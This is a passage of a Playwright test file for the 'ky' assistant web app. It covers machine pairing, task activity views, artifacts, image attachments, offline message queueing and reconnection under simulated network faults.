    await expect(zone).toHaveValue(far);
    await settings(page, "Machines");
    await addFrom(page, "Add", "Add a machine");
    await expect(panel(page).getByText(`Run this on the computer before ${there}.`)).toBeVisible();

    // A page that never opens Settings › Proactivity has it too.
    await page.reload();
    await settings(page, "Machines");
    await addFrom(page, "Add", "Add a machine");
    await expect(panel(page).getByText(`Run this on the computer before ${there}.`)).toBeVisible();
  } finally {
    await settings(page, "Proactivity");
    await zone.selectOption("");
    await expect(zone).toHaveValue("");
  }
});

test("adds a machine with a pairing code, then removes it", async ({ page }) => {
  await open(page);
  await settings(page, "Machines");
  // Escape closes the "+"'s menu and stays on the page.
  await panel(page).getByRole("button", { name: "Add", exact: true }).click();
  await expect(panel(page).getByRole("menuitem", { name: "Add a machine" })).toBeVisible();
  await page.keyboard.press("Escape");
  await expect(panel(page).getByRole("menu", { name: "Add" })).toBeHidden();
  await expect(panel(page).locator("#settings-machines")).toBeVisible();
  await addFrom(page, "Add", "Add a machine");
  const command = panel(page).getByLabel("Pairing command", { exact: true });
  await expect(command).toContainText(`ky runner add ${process.env.KY_STACK_URL}`);
  await expect(panel(page).getByText(/Run this on the computer before \d/)).toBeVisible();
  await page.screenshot({ path: SHOTS ? `${SHOTS}/machines-command.png` : undefined });
  const code = (await command.textContent())!.trim().split(" ").at(-1)!;

  // The command, run on the new machine.
  const added = pairable("webadd", `${REPO}/test-results/web-stack`);
  expect((await added.pair(process.env.KY_STACK_URL!, code)).code).toBe(0);
  const machine = panel(page).getByRole("button", { name: /^webadd/ });
  await expect(machine).toBeVisible();

  await machine.click();
  await panel(page).getByRole("button", { name: "Unpair this computer" }).click();
  const confirm = panel(page).getByRole("alertdialog", { name: "Unpair webadd" });
  await expect(confirm).toContainText("pair again");
  await confirm.getByRole("button", { name: "Unpair", exact: true }).click();
  await expect(panel(page).getByText("This machine is no longer paired.")).toBeVisible();
  await settings(page, "Machines");
  await expect(panel(page).getByRole("listitem").filter({ hasText: "webadd" })).toHaveCount(0);
});

test("leads with what a machine task is doing; its page says who did it, how long it took and what it cost", async ({ page }) => {
  await open(page);
  const id = crypto.randomUUID().slice(0, 8);
  await send(page, `machine@webmac [delay=4000] [tools=Bash:pnpm build] build ${id} with steps`);
  const today = panel(page).getByRole("region", { name: "Today" });
  const name = new RegExp(`^(?!Stop ).*build ${id}`);
  await expect(today.getByRole("button", { name })).toContainText(/Running pnpm build\s*· \d+s/);
  await expect(page.getByRole("button", { name: /^ky:/ })).toContainText("webmac: Running pnpm build");

  // Finished, it is one of the day's.
  await expect(today.getByRole("button", { name })).toHaveCount(0);
  const card = (await openEarlier(page)).getByRole("button", { name });
  await expect(card).not.toContainText("Running pnpm build");
  await card.click();
  await expect(page.getByRole("list", { name: "Steps" })).toContainText("pnpm build");
  await expect(panel(page).locator(".task-page-sub")).toContainText(/webmac.*\d+s.*1 turn · 1¢/);
  // Back is where it was: Earlier, with the day still open.
  await panel(page).getByRole("button", { name: "Earlier" }).click();
  await expect(card).toBeVisible();
});

test("shows a task without its markdown, its title and time each on one line", async ({ page }) => {
  await open(page);
  const id = crypto.randomUUID().slice(0, 8);
  await send(page, `machine@webmac **Lint** the *web* app ${id} and everything it imports from the packages beside it`);
  const name = new RegExp(`Lint the web app ${id}`);
  await expect(chat(page).getByText(new RegExp(`${id}.*finished`)).first()).toBeVisible();
  const card = (await openEarlier(page)).getByRole("button", { name });
  await expect(card).toBeVisible();
  await expect(card).not.toContainText("*");

  for (const token of [card.getByText(name), card.getByText(/^\d{1,2}:\d{2}/)]) {
    expect((await token.boundingBox())?.height).toBeLessThan(24);
  }

  // Opened, its steps read the agent's words without their markdown too.
  await card.click();
  const steps = page.getByRole("list", { name: "Steps" });
  await expect(steps).toContainText(`working on: Lint the web app ${id}`);
  await expect(steps).not.toContainText("*");
});

test("stops a machine task from Activity", async ({ page }) => {
  await open(page);
  const id = crypto.randomUUID().slice(0, 8);
  await send(page, `machine@webmac [delay=60000] a long web job ${id}`);
  const stop = panel(page).getByRole("button", { name: new RegExp(`^Stop .*long web job ${id}`) });
  await stop.click();
  await expect(stop).toBeHidden();
  await expect((await openEarlier(page)).getByRole("button", { name: new RegExp(`long web job ${id}`) })).toContainText(/stopped \d/);
});

test("opens and stops each of several running tasks from Activity", async ({ page }) => {
  await open(page);
  const id = crypto.randomUUID().slice(0, 8);
  const today = panel(page).getByRole("region", { name: "Today" });
  const jobs = ["first", "second", "third"].map((which) => `${which} of three ${id}`);

  for (const job of jobs) {
    await send(page, `machine@webmac [delay=60000] the ${job}`);
    await expect(today.getByRole("button", { name: new RegExp(`^Stop .*${job}`) })).toBeVisible();
  }

  // The newest leads; the two before it are one line, without their names.
  await expect(today.getByRole("button", { name: /^Stop .*of three/ })).toHaveCount(1);
  await today.getByRole("button", { name: "2 more running" }).click();
  const earlier = panel(page).getByRole("region", { name: "Earlier" });
  await expect(earlier.getByRole("button", { name: /^Today \d/ })).toHaveAttribute("aria-expanded", "true");

  // Each opens its page, and Earlier brings the list back.
  for (const job of jobs) {
    await earlier.getByRole("button", { name: new RegExp(`^(?!Stop ).*${job}`) }).click();
    await expect(panel(page).getByRole("region", { name: new RegExp(job) })).toBeVisible();
    await panel(page).getByRole("button", { name: "Earlier" }).click();
  }

  // Each stops by itself.
  const stops = earlier.getByRole("button", { name: new RegExp(`^Stop .*of three ${id}`) });
  await expect(stops).toHaveCount(3);

  for (const [stopped, job] of jobs.entries()) {
    await earlier.getByRole("button", { name: new RegExp(`^Stop .*${job}`) }).click();
    await expect(stops).toHaveCount(2 - stopped);
    await expect(earlier.getByRole("button", { name: new RegExp(job) })).toContainText(/stopped \d/);
  }

  await panel(page).getByRole("button", { name: "Today", exact: true }).click();
  await expect(today).toBeVisible();
  await expect(today.getByRole("button", { name: new RegExp(id) })).toHaveCount(0);
});

test("stops every working task at once from Activity", async ({ page }) => {
  await open(page);
  const today = panel(page).getByRole("region", { name: "Today" });
  await send(page, "machine@webmac [delay=60000] the first long job");
  await expect(today.getByRole("button", { name: /^Stop .*first long job/ })).toBeVisible();
  await send(page, "machine@webmac [delay=60000] the second long job");
  await expect(today.getByRole("button", { name: /^Stop .*second long job/ })).toBeVisible();
  await expect(today.getByRole("button", { name: "1 more running" })).toBeVisible();

  await today.getByRole("button", { name: "Stop all", exact: true }).click();
  await expect(today.getByRole("button", { name: /^Stop .*long job/ })).toHaveCount(0);
  await expect(today.getByRole("button", { name: "Stop all", exact: true })).toBeHidden();
  await expect(today.getByRole("button", { name: /more running$/ })).toBeHidden();
});

test("turns check-ins off and on from Activity, and keeps the choice after a reload", async ({ page }) => {
  await open(page);
  await openRoutines(page);
  const on = panel(page).getByRole("button", { name: "Check-ins on" });
  await expect(on).toHaveAttribute("aria-pressed", "true");
  await panel(page).getByRole("heading", { name: "Routines" }).screenshot({ path: SHOTS ? `${SHOTS}/check-ins-on.png` : undefined });

  await on.click();
  const off = panel(page).getByRole("button", { name: "Check-ins off" });
  await expect(off).toHaveAttribute("aria-pressed", "false");

  await page.reload();
  await openRoutines(page);
  // The stack is shared: leave check-ins on.
  await panel(page).getByRole("button", { name: "Check-ins off" }).click();
  await expect(panel(page).getByRole("button", { name: "Check-ins on" })).toBeVisible();
});

test("Earlier keeps a row per day that opens in place to its tasks", async ({ page }) => {
  await page.clock.install();
  await open(page);
  const id = crypto.randomUUID().slice(0, 8);

  for (let index = 0; index < 3; index++) {
    await send(page, `machine@webmac quick job ${id} ${index}`);
    // Finished, not just started: a job still running at the day's turn would land in Today.
    await expect(chat(page).getByText(`quick job ${id} ${index}" finished`)).toBeVisible();
  }

  await page.clock.fastForward("24:00:00");

  await panel(page).getByRole("button", { name: /^Earlier/ }).click();
  const earlier = panel(page).getByRole("region", { name: "Earlier" });
  const jobs = earlier.getByRole("button", { name: new RegExp(`quick job ${id}`) });
  const day = earlier.getByRole("button", { name: /^Yesterday \d+( · \d+ failed)?$/ });
  await expect(day).toHaveAttribute("aria-expanded", "false");
  await expect(jobs).toHaveCount(0);

  await day.click();
  await expect(jobs).toHaveCount(3);
  await day.click();
  await expect(jobs).toHaveCount(0);
});

test("Show earlier adds a week of days at a time, until none are left", async ({ page }) => {
  // One finished task a day for nine days, today's first.
  await page.routeWebSocket(/\/agents\/pi-agent\/me/, (socket) => {
    const server = socket.connectToServer();
    socket.onMessage((message) => server.send(message));

    server.onMessage((message) => {
      const frame = decodeServerFrame(String(message));

      if (frame?.type !== "tasks") return socket.send(message);

      const tasks = Array.from({ length: 9 }, (_, index) => {
        const at = Date.now() - index * 86_400_000;

        return { id: `day-${index}`, kind: "cloud", source: "", worker: "helper", title: `Day ${index}`, status: "done", summary: "", steps: [], session: null, agent: null, model: null, chat: null, created_at: at, updated_at: at, started_at: at, finished_at: at, turns: null, cost_usd: null };
      });

      socket.send(JSON.stringify({ ...frame, tasks }));
    });
  });

  await open(page);
  await panel(page).getByRole("button", { name: /^Earlier/ }).click();
  const earlier = panel(page).getByRole("region", { name: "Earlier" });
  const days = earlier.locator(".activity-day").filter({ hasNotText: /^Last / });
  await expect(days).toHaveCount(7);

  await earlier.getByRole("button", { name: "Show earlier" }).click();
  await expect(days).toHaveCount(9);
  await expect(earlier.getByRole("button", { name: "Show earlier" })).toHaveCount(0);

  await days.last().click();
  await expect(earlier.getByRole("button", { name: /^Day 8/ })).toBeVisible();
});

test("shows a task's screenshot and opens it in the lightbox", async ({ page }) => {
  await open(page);
  await send(page, "machine@webmac [attach] screenshot the web page");
  const thumbnail = page.getByRole("button", { name: "Open a fake screenshot" }).first();
  await thumbnail.click();

  const lightbox = page.getByRole("dialog", { name: "a fake screenshot" });
  await expect(lightbox.getByRole("img", { name: "a fake screenshot" })).toBeVisible();
  await lightbox.getByRole("button", { name: "Close" }).click();
  await expect(lightbox).toBeHidden();
});

test("Artifacts gathers what ky made: the sites it published and the screenshots tasks attached, by kind", async ({ page }) => {
  await open(page);
  const html = '<!doctype html><body style="margin:0;background:#e8eef7;font:64px sans-serif">Quarterly report</body>';
  await send(page, `tool site ${JSON.stringify({ action: "publish", title: "Quarterly report", html })}`);
  await expect(chat(page).locator("p", { hasText: /\(id [0-9a-f]{32},/ })).toBeVisible();
  await send(page, "machine@webmac [attach] screenshot the web page");
  await expect(page.getByRole("button", { name: "Open a fake screenshot" }).first()).toBeVisible();

  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "Artifacts" }).click();
  await expect(page).toHaveURL(/\?artifacts=all/);
  const artifacts = page.getByRole("region", { name: "Artifacts" });
  await expect(artifacts.getByRole("link", { name: "Open Quarterly report" })).toHaveAttribute("href", /^\/s\/[0-9a-f]{32}\/$/);
  await expect(artifacts.getByRole("button", { name: "Open a fake screenshot" }).first()).toBeVisible();

  // A site's share links open from its row's "…" menu, under the row, and close again.
  await expect(artifacts.getByRole("form", { name: "Share Quarterly report" })).toBeHidden();
  await artifacts.getByRole("button", { name: "More for Quarterly report" }).click();
  await artifacts.getByRole("menuitemcheckbox", { name: "Share links" }).click();
  await expect(artifacts.getByRole("menu")).toBeHidden();
  await expect(artifacts.getByRole("form", { name: "Share Quarterly report" })).toBeVisible();
  await artifacts.getByRole("button", { name: "Close share links" }).click();
  await expect(artifacts.getByRole("form", { name: "Share Quarterly report" })).toBeHidden();

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/artifacts.png` });

  await artifacts.getByRole("tab", { name: "Sites" }).click();
  await expect(page).toHaveURL(/\?artifacts=sites/);
  await expect(artifacts.getByRole("button", { name: "Open a fake screenshot" })).toBeHidden();
  await expect(artifacts.getByRole("link", { name: "Open Quarterly report" })).toBeVisible();

  await artifacts.getByRole("tab", { name: "Images" }).click();
  await expect(artifacts.getByRole("link", { name: "Open Quarterly report" })).toBeHidden();
  await artifacts.getByRole("button", { name: "Open a fake screenshot" }).first().click();
  await expect(page.getByRole("dialog", { name: "a fake screenshot" })).toBeVisible();
  await page.getByRole("dialog", { name: "a fake screenshot" }).getByRole("button", { name: "Close" }).click();

  await artifacts.getByRole("tab", { name: "Audio" }).click();
  await expect(artifacts.getByText("No audio yet.")).toBeVisible();

  await page.goBack();
  await expect(page).toHaveURL(/\?artifacts=images/);
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: /^Main chat/ }).click();
  await expect(artifacts).toBeHidden();
  await expect(chat(page).getByText("Shared with the user, shown under this report: a fake screenshot").last()).toBeVisible();
});

test("Artifacts files a sound saved as a video under Audio, and its card holds the whole player", async ({ page }) => {
  await open(page);
  await send(page, `machine@webmac [sh] ky attach ${REPO}/test/web/fixtures/sound.webm "Lecture audio"`);
  await expect(page.getByText(/sh exited 0/).first()).toBeVisible();

  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "Artifacts" }).click();
  const artifacts = page.getByRole("region", { name: "Artifacts" });
  await artifacts.getByRole("tab", { name: "Audio" }).click();
  const card = artifacts.getByRole("listitem").filter({ hasText: "Lecture audio" });
  await expect(card.getByText(/^Audio · /)).toBeVisible();
  await expect(card.getByRole("button", { name: /^Play/ })).toBeVisible();

  const save = await card.getByRole("link", { name: /^Save/ }).boundingBox();
  const edge = await card.boundingBox();
  expect(save && edge && save.x + save.width <= edge.x + edge.width - 8).toBe(true);

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/artifacts-audio.png` });


  await artifacts.getByRole("tab", { name: "Videos" }).click();
  await expect(artifacts.getByText("No videos yet.")).toBeVisible();
});

test("sends an image with a message, and refuses a fifth image", async ({ page }) => {
  await open(page);

  const files = (count: number) =>
    Array.from({ length: count }, (_, index) => ({ name: `pixel-${index}.png`, mimeType: "image/png", buffer: PIXEL }));

  const chooser = page.waitForEvent("filechooser");
  await page.getByRole("button", { name: "Attach images" }).click();
  await (await chooser).setFiles(files(1));
  await expect(page.getByRole("list", { name: "Images to send" }).getByRole("img")).toHaveCount(1);

  await send(page, "what is in this picture");
  await expect(page.getByText("echo: what is in this picture")).toBeVisible();
  await expect(page.getByRole("list", { name: "Images to send" })).toBeHidden();

  const again = page.waitForEvent("filechooser");
  await page.getByRole("button", { name: "Attach images" }).click();
  await (await again).setFiles(files(5));
  await expect(page.getByRole("alert")).toHaveText("Attach at most 4 images.");
  await expect(page.getByRole("list", { name: "Images to send" }).getByRole("img")).toHaveCount(4);
});

test("offers a reload when a new deploy is live and a draft would be lost", async ({ page }) => {
  let connections = 0;
  const closers: Array<() => Promise<void>> = [];

  // The network between the page and ky: the second connection's hello names a new deploy.
  await page.routeWebSocket(/\/agents\/pi-agent\/me/, (socket) => {
    connections++;
    const nth = connections;
    const server = socket.connectToServer();
    closers.push(() => socket.close());
    socket.onMessage((message) => server.send(message));

    server.onMessage((message) => {
      const frame = decodeServerFrame(String(message));
      socket.send(nth > 1 && frame?.type === "hello" ? JSON.stringify({ ...frame, version: "the-next-deploy" }) : message);
    });
  });

  await open(page);
  await composer(page).fill("a draft worth keeping");
  await closers.at(-1)!();

  const reload = page.getByRole("button", { name: "Reload", exact: true });
  await expect(reload).toBeVisible();
  await expect(composer(page)).toHaveValue("a draft worth keeping");
});

test("sends a message again after its socket drops before the answer, and pi takes it once", async ({ page }) => {
  const { connections, faults } = await network(page);
  await open(page);

  faults.dropOnAnswer = true;
  await send(page, "resent but taken once");
  await expect.poll(() => connections.length).toBe(2);
  await expect(page.getByRole("button", { name: /^ky: Connected/ })).toBeVisible();

  const [operationId] = connections[0]!.submits;
  await expect.poll(() => connections[1]!.submits).toEqual([operationId]);
  await expect
    .poll(() => connections[1]!.results.find((each) => each.id === operationId)?.result)
    .toMatchObject({ operationId, accepted: false });

  await expect(page.getByText("echo: resent but taken once")).toHaveCount(1);
  await expect(page.getByText("resent but taken once", { exact: true })).toHaveCount(1);
});

test("takes a message while offline and sends it when the socket opens again", async ({ page, context }) => {
  const { connections } = await network(page);
  await open(page);

  await context.setOffline(true);
  await connections[0]!.route.close();
  await expect(page.getByRole("button", { name: /^ky: Connected/ })).toHaveCount(0);

  // The composer still writes and sends; the message waits in the thread.
  await expect(composer(page)).toBeEnabled();
  await expect(composer(page)).toHaveAttribute("placeholder", "Offline · sends on reconnect");
  await send(page, "typed with no network");
  await expect(composer(page)).toHaveValue("");
  await expect(page.getByText("typed with no network", { exact: true })).toBeVisible();

  await context.setOffline(false);
  await expect(page.getByText("echo: typed with no network")).toBeVisible();
  await expect(page.getByText("typed with no network", { exact: true })).toHaveCount(1);
});

/** The messages written offline, waiting above the composer. */
const waitingList = (page: Page) => page.getByRole("list", { name: "Waiting to send" });

/** The submits that carried `text`, on every socket. */
const carrying = (frames: readonly SubmitFrame[], text: string) => frames.filter((frame) => JSON.stringify(frame.input).includes(text));

test("keeps a message written offline through a reload, waiting above the composer, and ky gets it once it's back", async ({ page }) => {
  const net = await network(page);
  await open(page);
  await net.offline();

  await send(page, "kept through the reload");
  await expect(waitingList(page).getByText("kept through the reload")).toBeVisible();
  await expect(page.getByText("Waiting for connection · 1", { exact: true })).toBeVisible();
  // It waits above the composer, not as a bubble in the thread.
  await expect(chat(page).locator(".turn").getByText("kept through the reload", { exact: true })).toHaveCount(0);

  // A reload (a lapsed sign-in, a deploy, the app swiped away) keeps it: the device has it.
  await page.reload();
  await expect(waitingList(page).getByText("kept through the reload")).toBeVisible();

  await net.online();
  await expect(chat(page).getByText("echo: kept through the reload")).toBeVisible();
  await expect(waitingList(page)).toHaveCount(0);
  await expect(chat(page).getByText("kept through the reload", { exact: true })).toHaveCount(1);
  expect(carrying(net.submitted(), "kept through the reload")).toHaveLength(1);

  // Answered, it's gone from the device too: another reload doesn't bring it back.
  await page.reload();
  await expect(page.getByRole("button", { name: /^ky: Connected/ })).toBeVisible();
  await expect(chat(page).getByText("kept through the reload", { exact: true })).toHaveCount(1);
  await expect(waitingList(page)).toHaveCount(0);
});

test("deletes or edits a message written offline before it goes, and ky never gets the one deleted", async ({ page }) => {
  const net = await network(page);
  await open(page);
  await net.offline();

  await send(page, "never leaves the device");
  await send(page, "edited while offline");
  await expect(page.getByText("Waiting for connection · 2", { exact: true })).toBeVisible();

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/waiting-to-send.png` });

  // Delete takes it back at once, offline: ky never had it.
  await waitingList(page).getByRole("button", { name: "Delete waiting message: never leaves the device" }).click();
  await expect(waitingList(page).getByRole("listitem")).toHaveCount(1);

  // Edit puts it back in the composer, out of the queue, to change and send again.
  await waitingList(page).getByRole("button", { name: "Edit waiting message: edited while offline" }).click();
  await expect(composer(page)).toHaveValue("edited while offline");
  await expect(waitingList(page)).toHaveCount(0);
  await composer(page).fill("edited while offline, then sent");
  await composer(page).press("Enter");
  await expect(waitingList(page).getByText("edited while offline, then sent")).toBeVisible();

  await page.reload();
  await expect(waitingList(page).getByRole("listitem")).toHaveCount(1);

  await net.online();
  await expect(chat(page).getByText("echo: edited while offline, then sent")).toBeVisible();
  expect(carrying(net.submitted(), "never leaves the device")).toEqual([]);
  expect(carrying(net.submitted(), "edited while offline")).toHaveLength(1);
});

test("a message written offline in one tab goes once, and shows once, when two tabs come back", async ({ page, context }) => {
  const net = await network(page);
  await open(page);
  await net.offline();
  await send(page, "two tabs, one message");
  await expect(waitingList(page).getByText("two tabs, one message")).toBeVisible();

  // A second tab opened while offline finds it on the device too.
  const other = await context.newPage();
  const otherNet = await network(other);
  otherNet.faults.connect = "refuse";
  await other.goto("/");
  await expect(waitingList(other).getByText("two tabs, one message")).toBeVisible();

  await net.online();
  await expect(chat(page).getByText("echo: two tabs, one message")).toBeVisible();
  // The tab that sent it tells the other, which drops it rather than sending it again.
  await expect(waitingList(other)).toHaveCount(0);

  await otherNet.online();
  await expect(chat(other).getByText("echo: two tabs, one message")).toBeVisible();
  await expect(chat(other).getByText("two tabs, one message", { exact: true })).toHaveCount(1);
  await expect(chat(page).getByText("two tabs, one message", { exact: true })).toHaveCount(1);
  expect(carrying([...net.submitted(), ...otherNet.submitted()], "two tabs, one message")).toHaveLength(1);
  await other.close();
});

test("a message that waited offline for hours tells the model so, and the user's bubble stays as written", async ({ page }) => {
  await page.clock.install();
  const net = await network(page);
  await open(page);
  await net.offline();

  await send(page, "written before the tunnel");
  await expect(waitingList(page).getByText("written before the tunnel")).toBeVisible();
  await page.clock.fastForward("03:00:00");

  await net.online();
  // The stand-in model echoes what it was given: the words, and the note after them.
  await expect(chat(page).getByText(/echo: written before the tunnel[\s\S]*written 3h ago while offline, delivered now/)).toBeVisible();
  await expect(chat(page).getByText("written before the tunnel", { exact: true })).toHaveCount(1);

  const [frame] = carrying(net.submitted(), "written before the tunnel");
  expect(frame?.waited).toBeGreaterThanOrEqual(3 * 3_600_000);
});

test("offline, a task's Stop is dimmed and says why, since a stop that landed later would stop the wrong thing", async ({ page }) => {
  const net = await network(page);
  await open(page);

  await send(page, "machine@webmac [delay=60000] a job to stop once back");
  const stop = panel(page).getByRole("button", { name: /^Stop .*job to stop once back/ });
  await expect(stop).toBeEnabled();

  await net.offline();
  await expect(stop).toBeDisabled();
  await expect(stop).toHaveAttribute("title", "Offline · works once ky reconnects");

  await net.online();
  await expect(stop).toBeEnabled();
  await stop.click();
  await expect(stop).toBeHidden();
});

test("an approval tapped offline shows as made and goes once ky is back", async ({ page }) => {
  const net = await network(page);
  await open(page);
  await connectExecutor(page);
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  await expect(page.getByRole("button", { name: /^ky: Connected/ })).toBeVisible();
  await send(page, `tool executor_execute ${JSON.stringify({ code: "approve gmail.send send mail to robin offline" })}`);
  const card = chat(page).getByRole("region", { name: "Approve this app action?" });
  await expect(card.getByText("send mail to robin offline")).toBeVisible();

  await net.offline();

  // The tap shows as made, and the card says it goes once ky is back.
  await card.getByRole("button", { name: "Approve" }).click();
  await expect(chat(page).getByText("Approved offline · goes to ky when it reconnects.")).toBeVisible();
  await expect(panel(page).getByRole("status").filter({ hasText: "1 change waits" })).toBeVisible();

  if (SHOTS) await page.screenshot({ path: `${SHOTS}/approval-offline.png` });

  await net.online();
  await expect(card).toBeHidden();
  await expect(chat(page).getByText(/did send mail to robin offline/).first()).toBeVisible();
});

/** A word that keeps one run's messages apart from another's on the shared stack. */
const nonce = () => crypto.randomUUID().slice(0, 8);

test("bad network: offline says Offline, and back online it reconnects at once, not after the backoff", async ({ page, context }) => {
  const { connections } = await network(page);
  await open(page);

  await context.setOffline(true);
  await connections.at(-1)!.route.close();
  await expect(pill(page, "Offline")).toBeVisible({ timeout: GRACE_MS + 2_000 });
  await expect(pill(page, "Offline").getByText("Offline", { exact: true })).toBeVisible();

  const text = `sent offline ${nonce()}`;
  await send(page, text);
  // Long enough for partysocket's backoff to reach seconds, had it kept retrying.
  await page.waitForTimeout(12_000);
  const before = connections.length;

  await context.setOffline(false);
  const back = Date.now();
  await expect.poll(() => connections.length).toBeGreaterThan(before);
  expect(connections.at(-1)!.at - back).toBeLessThan(2_000);
  await expect(pill(page, "Connected")).toBeVisible();
  await deliveredOnce(page, connections, text);
});

test("bad network: a half-open socket a message goes into is replaced within the liveness timeout, and the message lands once", async ({ page }) => {
  const { connections, freeze } = await network(page);
  await open(page);
  const dead = connections.at(-1)!;
  freeze(dead);

  const text = `into a dead socket ${nonce()}`;
  const sent = Date.now();
  await send(page, text);
  await expect.poll(() => connections.length, { timeout: PROBE_AFTER_SEND_MS + REPLY_MS + 5_000 }).toBeGreaterThan(connections.indexOf(dead) + 1);
  expect(connections.at(-1)!.at - sent).toBeLessThan(PROBE_AFTER_SEND_MS + REPLY_MS + 2_000);
  expect(dead.pings).toBe(1);
  await deliveredOnce(page, connections, text);
});

test("bad network: a half-open socket that goes quiet is pinged and replaced", async ({ page }) => {
  test.setTimeout(QUIET_MS + REPLY_MS + 30_000);
  const { connections, freeze } = await network(page);
  await open(page);
  const dead = connections.at(-1)!;
  freeze(dead);
  const frozen = Date.now();

  await expect.poll(() => connections.length, { timeout: QUIET_MS + REPLY_MS + 5_000 }).toBeGreaterThan(connections.indexOf(dead) + 1);
  expect(connections.at(-1)!.at - frozen).toBeLessThan(QUIET_MS + REPLY_MS + 2_000);
  expect(dead.pings).toBe(1);
  await expect(pill(page, "Connected")).toBeVisible();
});

test("bad network: a live socket the server keeps answering is never pinged, and a slow one is not taken for dead", async ({ page }) => {
  const { connections, faults } = await network(page);
  await open(page);
  const socket = connections.at(-1)!;

  faults.slowMs = 1_500;
  const text = `slow but sure ${nonce()}`;
  await send(page, text);
  await deliveredOnce(page, connections, text);
  faults.slowMs = 0;

  expect(connections.at(-1)).toBe(socket);
  await expect(pill(page, "Connected")).toBeVisible();
});

test("bad network: refused sockets say Can't reach ky, and the message waits and lands once ky answers", async ({ page }) => {
  const { connections, faults } = await network(page);
  await open(page);

  faults.connect = "refuse";
  await connections.at(-1)!.route.close();
  const text = `while refused ${nonce()}`;
  await send(page, text);
  await expect(pill(page, "Can't reach ky")).toBeVisible({ timeout: UNREACHABLE_AFTER_MS + 2_000 });
  await expect(pill(page, "Can't reach ky").getByText("Can't reach ky · retrying")).toBeVisible();
  await expect(composer(page)).toHaveAttribute("placeholder", "Sends when ky reconnects");

  faults.connect = null;
  await expect(pill(page, "Connected")).toBeVisible({ timeout: 15_000 });
  await deliveredOnce(page, connections, text);
});

test("bad network: sockets that open but never reach ky are replaced and say Can't reach ky", async ({ page }) => {
  const { connections, faults } = await network(page);
  await open(page);

  faults.connect = "black-hole";
  await connections.at(-1)!.route.close();
  const text = `into the void ${nonce()}`;
  await send(page, text);
  await expect(pill(page, "Reconnecting")).toBeVisible({ timeout: GRACE_MS + 2_000 });
  await expect(pill(page, "Can't reach ky")).toBeVisible({ timeout: UNREACHABLE_AFTER_MS + 2_000 });

  faults.connect = null;
  await expect(pill(page, "Connected")).toBeVisible({ timeout: FIRST_FRAME_MS + 5_000 });
  await deliveredOnce(page, connections, text);
});

test("bad network: a flapping socket delivers a message sent through it once, with no duplicate bubble", async ({ page }) => {
  const { connections, faults } = await network(page);
  await open(page);

  faults.flapMs = 400;
  await connections.at(-1)!.route.close();
  await expect.poll(() => connections.length).toBeGreaterThan(2);
  const text = `through the flapping ${nonce()}`;
  await send(page, text);
  await page.waitForTimeout(4_000);

  faults.flapMs = 0;
  await expect(pill(page, "Connected")).toBeVisible({ timeout: 20_000 });
  await deliveredOnce(page, connections, text);
});

test("bad network: frames lost on the way down come back with the snapshot after a reconnect", async ({ page }) => {
  const { connections, faults } = await network(page);
  await open(page);

  faults.dropDown = true;
  const text = `half heard ${nonce()}`;
  await send(page, text);
  await page.waitForTimeout(2_000);
  faults.dropDown = false;

  await connections.at(-1)!.route.close();
  await deliveredOnce(page, connections, text);
});

test("bad network: the pill says why ky is disconnected — reconnecting, can't reach, offline, signed out — and goes back to Connected", async ({ page, context }) => {
  test.setTimeout(120_000);
  const { connections, faults } = await network(page);
  await open(page);

  /** Each state at phone width, with the panel shut and open, then at desktop width, when KY_SHOTS names a folder. */
  const shoot = async (state: string) => {
    if (!SHOTS) return;
    await page.setViewportSize({ width: 420, height: 820 });
    const close = page.getByRole("button", { name: "Close panel" });

    if (await close.isVisible()) await close.click();
    await page.waitForTimeout(400);
    await page.screenshot({ path: `${SHOTS}/${state}-phone.png` });
    await page.getByRole("button", { name: /^ky: / }).click();
    await page.waitForTimeout(400);
    await page.screenshot({ path: `${SHOTS}/${state}-phone-panel.png` });
    await page.setViewportSize({ width: 1280, height: 860 });
    await page.waitForTimeout(400);
    await page.screenshot({ path: `${SHOTS}/${state}-desktop.png` });
  };

  await shoot("connected");

  faults.connect = "black-hole";
  await connections.at(-1)!.route.close();
  await expect(pill(page, "Reconnecting")).toBeVisible({ timeout: GRACE_MS + 2_000 });
  await shoot("reconnecting");
  await expect(pill(page, "Can't reach ky")).toBeVisible({ timeout: UNREACHABLE_AFTER_MS + 2_000 });
  await expect(panel(page).getByRole("status")).toHaveText(/^Can't reach ky/);
  await shoot("unreachable");
  faults.connect = null;
  await expect(pill(page, "Connected")).toBeVisible({ timeout: FIRST_FRAME_MS + 5_000 });

  await context.setOffline(true);
  await connections.at(-1)!.route.close();
  await expect(pill(page, "Offline")).toBeVisible({ timeout: GRACE_MS + 2_000 });
  await shoot("offline");
  await context.setOffline(false);
  await expect(pill(page, "Connected")).toBeVisible({ timeout: 5_000 });

  await context.clearCookies();
  await connections.at(-1)!.route.close();
  await expect(pill(page, "Signed out")).toBeVisible();
  await shoot("signed-out");

  // Signed in again (as in another tab), the socket's next retry gets through by itself, and Sign in goes.
  await signIn(page);
  await expect(pill(page, "Connected")).toBeVisible({ timeout: 15_000 });
  await expect(page.getByRole("button", { name: "Sign in", exact: true })).toHaveCount(0);
});

test("bad network: a running turn's output comes back after its socket went half-open", async ({ page }) => {
  const { connections, freeze } = await network(page);
  await open(page);
  await send(page, "gate");
  await expect(composer(page)).toHaveAttribute("placeholder", "Steer the running turn");

  const dead = connections.at(-1)!;
  freeze(dead);
  await release(page);
  // The network changed under the page: it checks the socket at once.
  await page.waitForTimeout(1_500);
  await page.evaluate(() => window.dispatchEvent(new Event("online")));

  await expect.poll(() => connections.length, { timeout: REPLY_MS + 5_000 }).toBeGreaterThan(connections.indexOf(dead) + 1);
  await expect(page.getByText(/^tool said: released after/).last()).toBeVisible();
  await expect(composer(page)).toHaveAttribute("placeholder", "Message ky");
});

test("keeps an unanswered message for its own chat when the page switches chats", async ({ page }) => {
  const { connections, faults } = await network(page);
  await open(page);

  // The first socket loses the submit, so it stays unanswered.
  faults.loseSubmits = true;
  await send(page, "held for the main chat");
  await expect.poll(() => connections[0]!.submits).toHaveLength(1);
  faults.loseSubmits = false;

  const chats = page.getByRole("navigation", { name: "Chats" });
  await chats.getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
